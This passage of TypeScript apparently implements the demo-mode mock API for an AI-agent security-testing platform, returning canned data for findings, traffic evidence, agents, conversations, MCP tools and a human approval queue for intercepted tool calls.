          return { binding: structuredClone(bd), request: mockEvidencePreview(body.req), response: mockEvidencePreview(body.resp) };
        }
        if (seg.length === 6 && seg[5] === "body" && m === "GET") {
          const bd = bindings.find((i) => i.id === seg[4]); if (!bd) throw new Error("evidence not found");
          const body = mockEvidenceBodies[bd.snapshot.source_traffic_id] ?? { req: "", resp: "" };
          return mockEvidencePreview(q.get("side") === "request" ? body.req : body.resp);
        }
        if (seg.length === 4 && m === "POST") {
          for (const ref of (Array.isArray(b.traffic_refs) ? (b.traffic_refs as MockBindingSeed[]) : [])) {
            if (!ref.traffic_id || bindings.some((i) => i.snapshot.source_traffic_id === ref.traffic_id)) continue;
            bindings.push({ id: String(++mockBindingSeq), finding_id: fid, snapshot_id: `snap-${ref.traffic_id}`, role: ref.role ?? "supporting", note: ref.note ?? "", position: bindings.length, created_at: nowISO(), snapshot: mockBuildSnapshot(ref.traffic_id) });
          }
          bump(); return mockTrafficSummary(fid);
        }
        if (seg.length === 5 && seg[4] === "order" && m === "PUT") {
          const order = Array.isArray(b.binding_ids) ? (b.binding_ids as string[]) : [];
          bindings.sort((l, r) => order.indexOf(l.id) - order.indexOf(r.id));
          bump(); return mockTrafficSummary(fid);
        }
        if (seg.length === 5 && (m === "PATCH" || m === "DELETE")) {
          const idx = bindings.findIndex((i) => i.id === seg[4]); if (idx < 0) throw new Error("evidence not found");
          if (m === "DELETE") bindings.splice(idx, 1);
          else { if (typeof b.role === "string") bindings[idx].role = b.role as TrafficEvidenceRole; if (typeof b.note === "string") bindings[idx].note = b.note; }
          bump(); return mockTrafficSummary(fid);
        }
        return mockTrafficSummary(fid);
      }
      if (seg.length === 3) {
        const f = mockFindings.find((x) => x.id === seg[2]); if (!f) return {};
        if (m === "PATCH") {
          if (typeof b.status === "string") f.status = b.status as typeof f.status;
          if (typeof b.report_state === "string") f.report_state = b.report_state as typeof f.report_state;
          if (typeof b.severity === "string") f.severity = b.severity as typeof f.severity;
          if (typeof b.name === "string") f.name = b.name;
          if (typeof b.vulnclass === "string") f.vulnclass = b.vulnclass;
        }
        const ctx = q.get("context_task") ? mockTasks.find((i) => i.id === q.get("context_task")) : undefined;
        const inherited = !!(ctx && f.task_id && f.task_id !== ctx.id && ctx.source_task_ids?.includes(f.task_id));
        return { ...f, finding_id: f.id, traffic_count: mockTrafficCount(f.id), ...(inherited ? { inherited: true, source_task_id: f.task_id } : {}) };
      }
      const withFid = (f: (typeof mockFindings)[number]) => ({ ...f, report: undefined, finding_id: f.id, traffic_count: mockTrafficCount(f.id) });
      if (task) {
        const sources = new Set(mockTasks.find((i) => i.id === task)?.source_task_ids ?? []);
        return mockFindings.filter((f) => f.task_id === task || (!!f.task_id && sources.has(f.task_id))).map((f) => ({ ...withFid(f), ...(f.task_id !== task ? { inherited: true, source_task_id: f.task_id } : {}) }));
      }
      if (!q.has("page") && !q.has("limit")) return mockFindings.map(withFid);
      const list = mockApplyAssetScope(mockFilterFindings(q), q.get("asset_scope")).sort((a, b) =>
        q.get("sort") === "severity" ? SEV_ORD[b.severity] - SEV_ORD[a.severity] || +new Date(b.ts) - +new Date(a.ts) : +new Date(b.ts) - +new Date(a.ts),
      );
      const p = paginate(list, q, 20, 200, "limit");
      return { items: p.items.map(withFid), total: p.total, page: p.page, page_size: p.size };
    }
    if (path === "/exploration/intents") {
      if (!q.has("page")) return mockIntents;
      const before = Number(q.get("before") ?? 0), lim = Math.max(1, Number(q.get("limit") ?? 300));
      const list = before > 0 ? mockIntents.filter((i) => Number(i.id.replace(/\D/g, "") || i.id) < before) : mockIntents;
      return { items: list.slice(0, lim), has_more: list.length > lim };
    }
    if (path === "/exploration/tokens") return { workers: D.tokenWorkers, sessions: D.tokenSessions, total: (task ? mockTasks.find((i) => i.id === task)?.tokens : undefined) ?? D.tokenTotal };
    if (path === "/exploration/nodes") {
      const all = D.explorationGraph.nodes, kinds = new Set((q.get("kind") ?? "").split(",").filter(Boolean)), states = new Set((q.get("state") ?? "").split(",").filter(Boolean));
      const needle = (q.get("q") ?? "").trim().toLowerCase(), asc = q.get("order") === "asc";
      const rank = (id: string) => all.findIndex((n) => n.id === id);
      const matched = all.filter((n) => (!kinds.size || kinds.has(n.type)) && (!states.size || states.has(n.state)) && (!needle || `${n.payload ?? ""} ${n.origin} ${n.id}`.toLowerCase().includes(needle.replace(/^#/, ""))))
        .sort((a, b) => (asc ? 1 : -1) * (Date.parse(a.ts) - Date.parse(b.ts) || rank(a.id) - rank(b.id)));
      const p = paginate(matched, q, 20, 200);
      const onPage = new Set(p.items.map((n) => n.id)), edges = D.explorationGraph.edges.filter((e) => onPage.has(e.src) || onPage.has(e.dst));
      const refs: Record<string, (typeof all)[number]> = {}, assets: Record<string, ReturnType<typeof D.nodeAssetsFor>> = {};
      for (const e of edges) for (const id of [e.src, e.dst]) if (!onPage.has(id) && !refs[id]) { const n = all.find((x) => x.id === id); if (n) refs[id] = n; }
      for (const id of new Set([...onPage, ...Object.keys(refs)])) { const anc = D.nodeAssetsFor(id); if (anc.length) assets[id] = anc; }
      return { ...p, edges, refs, assets };
    }
    if (seg[1] === "activity") {
      if (seg.length === 2) { const since = Number(q.get("since") ?? 0), lim = Math.max(1, Number(q.get("limit") ?? 300)), items = mockActivity.filter((i) => i.seq > since).slice(0, lim); return { items, cursor: items.length ? items[items.length - 1].seq : since }; }
      const a = mockActivity.find((x) => x.seq === Number(seg[2]));
      return { detail: a?.detail ?? a?.summary ?? "" };
    }
  }

  // Agents, Conversations, Tools, MCP, Skills, Visibility
  if (seg[0] === "agents") {
    if (seg.length === 1 && m === "POST") return { id: "9", key: String(b.key ?? "custom"), name: String(b.name ?? ""), role: "custom", builtin: false, enabled: true };
    if (seg.length === 2 && m === "GET") return D.agentDetail(seg[1]);
    if (seg[2] === "triggers" && m === "GET") return { triggers: [] };
    if (seg[2] === "prompts") return { versions: D.agentDetail(seg[1]).versions };
    if (seg[2] === "variables") return { variables: D.agentDetail(seg[1]).variables };
    if (seg[2] === "prompt" && seg[3] === "preview") return { rendered: String(b.template ?? "").replace(/\{\{\.(\w+)\}\}/g, "«$1»") };
    if (seg[2] === "visibility" && m === "GET") return D.agentDetail(seg[1]).visibility;
  }
  if (seg[0] === "conversations") {
    if (seg.length === 1 && m === "GET") {
      sortMockConversations();
      return { conversations: structuredClone(mockConversations.map((c) => ({ ...c, running: mockRetests.some((i) => i.conversation_id === c.id && ["pending", "running"].includes(i.status)) }))) };
    }
    if (seg.length === 1 && m === "POST") {
      const now = nowISO(), conv: Conversation = { id: maxId(mockConversations) + 1, agent_key: String(b.agent_key ?? "mainagent"), title: String(b.title ?? "").trim() || "New conversation", llm_profile_id: typeof b.llm_profile_id === "number" ? b.llm_profile_id : undefined, pinned: false, created_at: now, updated_at: now };
      mockConversations.unshift(conv); return structuredClone(conv);
    }
    if (path === "/conversations/delete/batch" && m === "POST") {
      const ids = Array.isArray(b.ids) ? [...new Set(b.ids.map(Number).filter((id) => Number.isInteger(id) && id > 0))] : [];
      return { items: ids.map((id) => { const idx = mockConversations.findIndex((i) => i.id === id); if (idx < 0) return { id, ok: false, error: "conversation not found" }; mockConversations.splice(idx, 1); stopMockRetest(id); for (const r of mockRetests) if (r.conversation_id === id) r.conversation_id = null; return { id, ok: true }; }) };
    }
    const cid = Number(seg[1]);
    if (seg.length === 2 && m === "PATCH") {
      const c = mockConversations.find((i) => i.id === cid); if (!c) return {};
      if (typeof b.title === "string") c.title = b.title.trim();
      if (typeof b.pinned === "boolean") { c.pinned = b.pinned; c.pinned_at = b.pinned ? (c.pinned_at ?? nowISO()) : null; }
      c.updated_at = nowISO(); sortMockConversations(); return structuredClone(c);
    }
    if (seg.length === 2 && m === "DELETE") {
      stopMockRetest(cid); const idx = mockConversations.findIndex((i) => i.id === cid); if (idx >= 0) mockConversations.splice(idx, 1);
      for (const r of mockRetests) if (r.conversation_id === cid) r.conversation_id = null;
      return { deleted: cid };
    }
    if (seg[2] === "messages") {
      const msgs = mockRetestMessages[cid] ?? D.conversationMessages[cid] ?? [];
      if (seg.length === 3 && m === "GET") return { items: msgs, cursor: msgs.length ? msgs[msgs.length - 1].seq : 0, running: mockRetests.some((i) => i.conversation_id === cid && ["pending", "running"].includes(i.status)) };
      if (seg.length === 4) { const a = msgs.find((x) => x.seq === Number(seg[3])); return { detail: a?.detail ?? a?.summary ?? "" }; }
      if (m === "POST") return { status: "ok" };
    }
    if (seg[2] === "stop") { stopMockRetest(cid); return { status: "stopped" }; }
  }
  if (path === "/tools/custom" && m === "POST") return { key: String(b.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "(demo) Sample tool execution output.", is_error: false };
  if (seg[0] === "mcp") {
    if (seg.length === 1 && m === "POST") return { id: 3 };
    if (seg[2] === "tools" || seg[2] === "refresh") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
    if (seg.length === 2 && m === "DELETE") return { deleted: Number(seg[1]) };
  }
  if (seg[0] === "skills") {
    if (seg.length === 1 && m === "POST") return { name: String(b.name ?? "new-skill") };
    if (seg[2] === "usage") return { calls: D.skillCalls };
    if (seg[2] === "files") return seg.length === 3 ? { files: ["SKILL.md"] } : { content: "# SKILL.md\n\n(demo) This is a sample description file for this skill.", file: seg.slice(3).join("/") };
  }
  if (seg[0] === "visibility" && m === "GET") return { agents: [] };

  // Intercept
  if (seg[0] === "intercept") {
    if (seg[1] === "rules" && seg[3] === "toggle") return { ok: true, enabled: b.enabled ?? true };
    if (path === "/intercept/pending" && m === "GET") return { pending: mockInterceptHistory.filter((r) => r.status === "pending") };
    if (seg[1] === "pending" && seg[3] === "decide") {
      const id = Number(seg[2]), row = mockInterceptHistory.find((r) => r.id === id) ?? mockInterceptPending.find((r) => r.id === id);
      if (row?.status !== "pending") throw new Error("approval already processed or not found; refresh the records");
      if (b.decision !== "allowed" && b.decision !== "denied") throw new Error("invalid approval action");
      row.status = b.decision; row.decided_at = nowISO();
      const det = mockInterceptDetails[id];
      if (det) Object.assign(det, { effective_action: b.decision === "allowed" ? "allow" : "deny", decision_reason: b.decision === "allowed" ? "Manually allowed" : "Manually denied", execution_status: b.decision === "allowed" ? "unknown" : "not_executed", output: b.decision === "allowed" ? "Demo mode did not execute the tool." : "" });
      return { ok: true };
    }
    if (seg[1] === "history" && seg.length === 3) {
      const row = mockInterceptHistory.find((r) => r.id === Number(seg[2]));
      if (!row) throw new Error("approval record not found");
      return { ...row, audit: mockInterceptDetails[row.id] ?? null };
    }
    if (seg[1] === "pending" && seg.length === 3 && m === "GET") return mockInterceptPending.find((p) => p.id === Number(seg[2])) ?? null;
    if (path === "/intercept/history" || seg[1] === "task") {
      const status = q.get("status") || "", ds = q.get("decision_source") || "", db = q.get("decided_by") || "";
      if (status && !["pending", "allowed", "denied", "timeout"].includes(status)) throw new Error("invalid approval status");
      if (ds && !["model", "rule", "target", "unknown"].includes(ds)) throw new Error("invalid decision source");
      if (db && !["human", "rule", "model", "system"].includes(db)) throw new Error("invalid decided_by");
      const filtered = mockInterceptHistory.filter((r) => {
        const src = r.decision_source || (r.rule_id ? "rule" : r.reason?.startsWith("[model]") ? "model" : "unknown");
        return (seg[1] !== "task" || r.task_id === decodeURIComponent(seg[2])) && (!status || r.status === status) && (!ds || src === ds) && (!db || r.decided_by === db);
      });
      if (!q.has("page") && !q.has("size") && !status && !ds && !db) return { items: filtered, total: filtered.length };
      const p = paginate(filtered, q);
      return { items: p.items, total: p.total, page: p.page, page_size: p.size };
    }
    if (path === "/intercept/judge" && m === "PUT") return { ok: true };
  }

  if (seg.at(-1) === "side-questions") {
    if (m === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (m === "POST") throw new Error("demo mode does not support side questions");
  }
  if (["POST", "PUT", "PATCH", "DELETE"].includes(m)) return { ok: true };
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(path) ? [] : {};
}
